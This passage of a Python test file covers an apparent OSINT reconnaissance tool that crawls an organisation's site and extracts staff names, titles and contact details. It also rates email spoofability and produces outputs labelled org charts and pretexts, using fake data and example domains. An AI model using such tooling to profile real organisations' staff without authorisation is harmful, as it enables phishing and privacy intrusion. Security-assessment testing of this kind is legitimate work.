    from osint.models import Employee, PageExtraction
    from osint.tools.crawler import FetchedPage

    urls = [f"https://x.edu/p{i}" for i in range(4)]

    class FakeFetcher:
        def fetch_page(self, url):
            return FetchedPage(url=url, content_type="html", text=f"Person {url[-1]} works here." + " " * 60,
                               links=[], html="")

    active, peak, lock = [0], [0], threading.Lock()

    def slow_llm(schema, prompt):
        with lock:
            active[0] += 1
            peak[0] = max(peak[0], active[0])
        _time.sleep(0.15)
        with lock:
            active[0] -= 1
        n = next(u[-1] for u in urls if u in prompt)
        if n == "2":
            raise RuntimeError("model down")
        return PageExtraction(employees=[Employee(name=["Ann Lee", "Bo Diaz", "Cy Park", "Di Wong"][int(n)])])

    monkeypatch.setattr(graph, "LLM_WORKERS", 3)
    monkeypatch.setattr(graph, "_fetcher", lambda scope: FakeFetcher())
    monkeypatch.setattr(graph, "invoke_structured", slow_llm)
    out = graph.extract_people({"target": {"name": "X"}, "scope_domain": "x.edu", "people_urls": urls})
    assert peak[0] > 1                                            # calls overlapped
    assert [v["url"] for v in out["pages_visited"]] == urls       # log stays in crawl order
    assert [v["status"] for v in out["pages_visited"]] == ["ok", "ok", "llm error", "ok"]
    assert [e["name"] for e in out["employees"]] == ["Ann Lee", "Bo Diaz", "Di Wong"]


def test_extract_page_merges_windows_and_retries_on_the_right_one(monkeypatch):
    from osint import graph
    from osint import heuristic as _h
    monkeypatch.setattr(_h, "fill_from_cards", lambda people, html, missing: ([], 0))  # exercise the LLM retry
    from osint.models import Employee, PageExtraction, RoleContact
    from osint.tools.crawler import FetchedPage

    names = ["Ann Lee", "Bo Diaz", "Cy Park", "Di Wong", "Ed Fox", "Fay Orr", "Gus Kim"]
    page = FetchedPage(url="https://x.edu/dir", content_type="html", text="", links=[],
                       html="".join(f"<h3>{n}</h3>" for n in names))
    prompts = []

    def fake(schema, prompt):
        prompts.append(prompt)
        if "RETRY" in prompt or "were not in your answer" in prompt:
            return PageExtraction(employees=[Employee(name=n) for n in names])
        if "WINDOW-ONE" in prompt:
            return PageExtraction(employees=[Employee(name="Ann Lee")],
                                  role_contacts=[RoleContact(label="Help desk", email="help@x.edu")])
        return PageExtraction(employees=[Employee(name="Ann Lee"), Employee(name="Bo Diaz")],
                              role_contacts=[RoleContact(label="Help desk", email="help@x.edu")])

    monkeypatch.setattr(graph, "invoke_structured", fake)
    result, note, errors = graph._extract_page("X", page, ["WINDOW-ONE Ann Lee", "WINDOW-TWO Cy Park Di Wong Ed Fox"])
    assert [e.name for e in result.employees][:2] == ["Ann Lee", "Bo Diaz"] and len(result.role_contacts) == 1
    assert len(result.employees) == 7 and "retry added 5" in note and not errors
    assert "WINDOW-TWO" in prompts[-1]                               # retried on the window with the missing names


def test_summarize_without_llm_still_builds_everything(monkeypatch):
    from osint import graph

    def down(schema, prompt):
        raise RuntimeError("All models failed: quota")

    monkeypatch.setattr(graph, "invoke_structured", down)
    people = [{"name": "Ann Lee", "title": "Director of Information Technology", "email": "alee@x.edu",
               "phone": "309-555-1000", "source_url": "https://x.edu/it", "affiliation": "employee"},
              {"name": "Bo Diaz", "title": "Help Desk Technician", "department": "Information Technology",
               "email": "bdiaz@x.edu", "source_url": "https://x.edu/it", "affiliation": "employee"},
              {"name": "Cy Park", "title": "Payroll Coordinator", "source_url": "https://x.edu/hr",
               "affiliation": "employee"}]
    out = graph.summarize({"target": {"name": "X College", "website": "https://x.edu"}, "scope_domain": "x.edu", "employees": people,
                           "documents": []})
    text = out["summary"]["executive_summary"]
    assert text.startswith("X College's public website lists 3 employees, 2 of them with a direct email")
    assert "no language model" in text
    assert "spoofing risk for the domain is rated high" in graph.fallback_summary(
        {"email_security": {"spoofability": "high"}}, [], {})
    assert out["summary"]["findings"] and out["errors"] and "factual summary" in out["log"][0]
    assert "org_chart" in out and "pretexts" in out                 # later steps were not skipped
    assert "email_format" in out


def test_recall_gap_is_filled_from_cards_without_a_second_llm_call(monkeypatch):
    from osint import graph
    from osint.models import Employee, PageExtraction
    from osint.tools.crawler import FetchedPage

    names = ["Ann Lee", "Bo Diaz", "Cy Park", "Di Wong", "Ed Fox", "Fay Orr"]
    html = "<main>" + "".join(f"<div><h3>{n}</h3><p>Advisor, Example Corp</p></div>" for n in names) + "</main>"
    calls = []

    def fake(schema, prompt):
        calls.append(prompt)
        return PageExtraction(employees=[Employee(name="Ann Lee", title="Advisor, Example Corp")])

    monkeypatch.setattr(graph, "invoke_structured", fake)
    page = FetchedPage(url="https://x.edu/team", content_type="html", text="", links=[], html=html)
    result, note, errors = graph._extract_page("X", page, ["text"])
    assert len(calls) == 1                                          # no retry call
    assert sorted(e.name for e in result.employees) == sorted(names)
    assert "5 more read from the page's cards (no extra LLM call)" in note and not errors


def _html_response(url, requests, io, status=200, headers=None):
    r = requests.Response()
    r.status_code, r.url = status, url
    r.headers["Content-Type"] = "text/html; charset=utf-8"
    r.headers.update(headers or {})
    body = io.BytesIO(b"<html><main>Jane Doe jdoe@x.edu</main></html>")

    class Raw:
        def read(self, n, decode_content=True):
            return body.read(n)
    r.raw = Raw()
    return r


def test_transient_page_errors_are_retried(tmp_path, monkeypatch):
    from osint.tools import crawler

    sleeps = []
    monkeypatch.setattr(crawler.cancel, "sleep", sleeps.append)
    monkeypatch.setattr(crawler, "FETCH_RETRIES", 1)
    seen = []

    def flaky(url, requests, io):
        seen.append(url)
        if len(seen) == 1:
            return _html_response(url, requests, io, 503, {"Retry-After": "7"})
        return _html_response(url, requests, io)

    f, calls = _fake_fetcher(tmp_path, monkeypatch, flaky)
    page = f.fetch_page("https://www.x.edu/staff")
    assert "Jane Doe" in page.text and len(calls) == 2
    assert 7.0 in sleeps  # honored Retry-After


def test_page_gives_up_after_retries(tmp_path, monkeypatch):
    import requests as rq

    from osint.tools import crawler

    monkeypatch.setattr(crawler.cancel, "sleep", lambda s: None)
    monkeypatch.setattr(crawler, "FETCH_RETRIES", 1)

    def dead(url, requests, io):
        raise rq.Timeout("slow")

    f, calls = _fake_fetcher(tmp_path, monkeypatch, dead)
    with pytest.raises(crawler.FetchError):
        f.fetch_page("https://www.x.edu/staff")
    assert len(calls) == 2


def test_robots_timeout_is_retried_before_blocking_the_site(tmp_path, monkeypatch):
    import requests as rq

    from osint.tools import crawler

    monkeypatch.setattr(crawler.cancel, "sleep", lambda s: None)
    f, calls = _fake_fetcher(tmp_path, monkeypatch, None)
    del f._robots["https://www.x.edu"]
    tries = []

    def get(url, **kw):
        tries.append(url)
        if len(tries) < 3:
            raise rq.ConnectionError("reset")
        r = rq.Response()
        r.status_code, r._content = 200, b"User-agent: *\nDisallow: /private\n"
        return r

    monkeypatch.setattr(f.session, "get", get)
    assert f.robots_allows("https://www.x.edu/staff")
    assert not f.robots_allows("https://www.x.edu/private/x")
    assert len(tries) == 3


def test_crawler_retry_after_header():
    from osint.tools.crawler import _retry_after

    assert _retry_after("5", 2) == 5
    assert _retry_after("9999", 2) == 30
    assert _retry_after("Wed, 21 Oct 2026 07:28:00 GMT", 2) == 2
    assert _retry_after(None, 4) == 4


def test_email_hardening_steps_fit_the_actual_records():
    from osint.tools.dns_recon import hardening_steps, parse_dmarc, parse_spf

    strict_spf = parse_spf(["v=spf1 include:_spf.google.com -all"])
    quarantine = parse_dmarc(["v=DMARC1; p=quarantine; rua=mailto:d@x.edu"])
    steps = hardening_steps(strict_spf, quarantine)
    assert steps == ["Move DMARC from p=quarantine to p=reject after reviewing the aggregate reports."]
    assert not any("SPF" in s for s in steps)  # SPF already ends with -all: don't tell the client to fix it
    assert hardening_steps(strict_spf, parse_dmarc(["v=DMARC1; p=reject; rua=mailto:d@x.edu"])) == []
    weak = hardening_steps(parse_spf(["v=spf1 ?all"]), parse_dmarc(["v=DMARC1; p=reject; pct=50"]))
    assert any("pct" in s for s in weak) and any("rua=" in s for s in weak) and any("?all" in s for s in weak)


def test_spoofing_finding_recommendation_uses_hardening_steps():
    from osint import analysis
    from osint.tools.dns_recon import parse_dmarc, parse_spf

    sec = {"domain": "x.edu", "spoofability": "medium", "reasons": [], "senders": [],
           "spf": parse_spf(["v=spf1 -all"]), "dmarc": parse_dmarc(["v=DMARC1; p=quarantine; rua=mailto:a@x.edu"])}
    f = analysis.baseline_findings({"employees": [], "email_security": sec})[0]
    assert "p=reject" in f["recommendation"] and "SPF" not in f["recommendation"]


def test_unreachable_host_is_not_retried(tmp_path, monkeypatch):
    import requests as rq

    from osint.tools import crawler

    monkeypatch.setattr(crawler.cancel, "sleep", lambda s: None)
    f, _ = _fake_fetcher(tmp_path, monkeypatch, None)
    del f._robots["https://www.x.edu"]
    tries, timeouts = [], []

    def get(url, **kw):
        tries.append(url)
        timeouts.append(kw.get("timeout"))
        raise rq.ConnectTimeout("no answer")

    monkeypatch.setattr(f.session, "get", get)
    assert not f.robots_allows("https://www.x.edu/staff")  # RFC 9309: unreachable -> stay out
    assert len(tries) == 1
    assert timeouts[0][0] <= crawler.CONNECT_TIMEOUT  # (connect, read) split


def test_department_copied_from_title_is_replaced_by_page_heading(monkeypatch):
    from osint import graph
    from osint.models import Employee, PageExtraction
    from osint.tools.crawler import FetchedPage

    html = ("<h1>Education Department Faculty &amp; Staff</h1><h3>Colleen Slane</h3><p>Assessment Coordinator</p>"
            "<h3>Juan Ríos Vega</h3><p>Associate Professor</p>")

    def fake_llm(schema, prompt):  # the model put each title in the department field too
        return PageExtraction(employees=[
            Employee(name="Colleen Slane", title="Assessment Coordinator", department="Assessment Coordinator"),
            Employee(name="Juan Ríos Vega", title="Associate Professor", department=None)])

    class F:
        def fetch_page(self, url):
            return FetchedPage(url=url, content_type="html", links=[], html=html,
                               text="Colleen Slane Assessment Coordinator Juan Ríos Vega Associate Professor")

    monkeypatch.setattr(graph, "_fetcher", lambda scope: F())
    monkeypatch.setattr(graph, "invoke_structured", fake_llm)
    out = graph.extract_people({"target": {"name": "X"}, "scope_domain": "x.edu", "people_urls": ["https://x.edu/ed"]})
    depts = {e["name"]: e["department"] for e in out["employees"]}
    assert depts == {"Colleen Slane": "Education Department Faculty & Staff",
                     "Juan Ríos Vega": "Education Department Faculty & Staff"}


def test_role_mailbox_on_two_pages_is_listed_once(monkeypatch):
    from osint import graph
    from osint.models import Employee, PageExtraction, RoleContact
    from osint.tools.crawler import FetchedPage

    def fake_llm(schema, prompt):
        return PageExtraction(employees=[Employee(name="Ann Lee", title="Director")],
                              role_contacts=[RoleContact(label="President's Office",
                                                                       email="president@x.edu")])

    class F:
        def fetch_page(self, url):
            phone = " (309) 555-0100" if url.endswith("/b") else ""
            return FetchedPage(url=url, content_type="html", links=[], html="<h3>Ann Lee</h3><p>president@x.edu</p>",
                               text="Ann Lee Director. Write to president@x.edu" + phone)

    monkeypatch.setattr(graph, "_fetcher", lambda scope: F())
    monkeypatch.setattr(graph, "invoke_structured", fake_llm)
    out = graph.extract_people({"target": {"name": "X"}, "scope_domain": "x.edu",
                                "people_urls": ["https://x.edu/a", "https://x.edu/b"]})
    assert [r["email"] for r in out["role_contacts"]] == ["president@x.edu"]


def test_superseded_document_versions_are_a_finding():
    from osint.analysis import superseded_documents

    docs = [{"title": "Faculty Handbook", "url": "https://x.edu/20050308_Faculty_Handbook.pdf", "sensitivity": "medium",
             "metadata": {"created": "2005-03-08"}},
            {"title": "Faculty Handbook", "url": "https://x.edu/Faculty_Handbook.pdf", "sensitivity": "high",
             "metadata": {"created": "2026-07-30"}},
            {"title": "IT Policy 501", "url": "https://x.edu/p501"}, {"title": "IT Policy 507", "url": "https://x.edu/p507"}]
    found = superseded_documents(docs)
    assert len(found) == 1 and found[0]["title"] == "2 versions of 'Faculty Handbook' are public"
    assert found[0]["severity"] == "medium"                     # the old copy is itself sensitive
    assert found[0]["evidence"].startswith("2005: ")            # oldest first


def test_verify_contact_needs_the_exact_email_and_a_real_phone_run():
    page = ("Ann Jones, Registrar, ajdoe@x.edu. Mail: 1501 W Bradley Ave, Peoria, IL 61625 309-677-3000. "
            "Help desk: helpdesk [at] x [dot] edu, +1 (309) 677‑2587 ext. 12")
    assert analysis.verify_contact("jdoe@x.edu", None, page) == (None, None)              # only 'ajdoe@' is on the page
    assert analysis.verify_contact("ajdoe@x.edu", None, page)[0] == "ajdoe@x.edu"
    assert analysis.verify_contact("helpdesk@x.edu", None, page)[0] == "helpdesk@x.edu"   # obfuscated spelling
    assert analysis.verify_contact(None, "(625) 309-6773", page)[1] is None                # ZIP + next number glued
    assert analysis.verify_contact(None, "(309) 677-3000", page)[1] == "(309) 677-3000"
    assert analysis.verify_contact(None, "(309) 677-2587 ext. 12", page)[1] == "(309) 677-2587 ext. 12"
    assert analysis.verify_contact(None, "(309) 677-3000, (309) 555-0000", page)[1] == "(309) 677-3000"


def test_models_read_obfuscated_emails():
    from osint.models import Employee, RoleContact

    assert Employee(name="Jo Doe", email="JDoe [at] X.edu").email == "jdoe@x.edu"
    assert RoleContact(label="IT", email="help(at)x(dot)edu").email == "help@x.edu"
    assert Employee(name="Jo Doe", email="not an email").email is None


def test_ip_and_single_label_targets_are_their_own_scope():
    from osint.tools.crawler import in_scope, registered_domain, scope_label

    assert registered_domain("http://127.0.0.1:8765/") == "127.0.0.1"          # was '0.1'
    assert registered_domain("http://[::1]:8000/x") == "::1"
    assert registered_domain("http://localhost:8501/") == "localhost"
    assert registered_domain("https://www.cs.bradley.edu/x") == "bradley.edu"
    assert registered_domain("https://www.ox.ac.uk/") == "ox.ac.uk"
    assert in_scope("http://127.0.0.1:8765/staff/1.html", "127.0.0.1")
    assert not in_scope("http://10.0.0.1/", registered_domain("http://127.0.0.1/"))   # '.0.1' matched it
    assert scope_label("127.0.0.1") == "127.0.0.1" and scope_label("bradley.edu") == "*.bradley.edu"


def test_lab_ip_target_skips_dns_certificate_and_archive_lookups(monkeypatch):
    from osint import graph
    from osint.tools import wayback

    def never(*a, **k):
        raise AssertionError("third-party lookup for a target without a domain name")

    monkeypatch.setattr(graph, "email_security", never)
    monkeypatch.setattr(graph, "enumerate_subdomains", never)
    monkeypatch.setattr(wayback, "CHECK_LIMIT", 5)
    monkeypatch.setattr(wayback, "archived_urls", never)
    state = {"target": {"name": "Lab", "website": "http://127.0.0.1:8765/"}}
    out = graph.infra_recon(state)
    assert out["subdomains"] == {} and "skipped" in out["log"][0]
    assert "skipped" in graph.archive_recon(state)["log"][0]
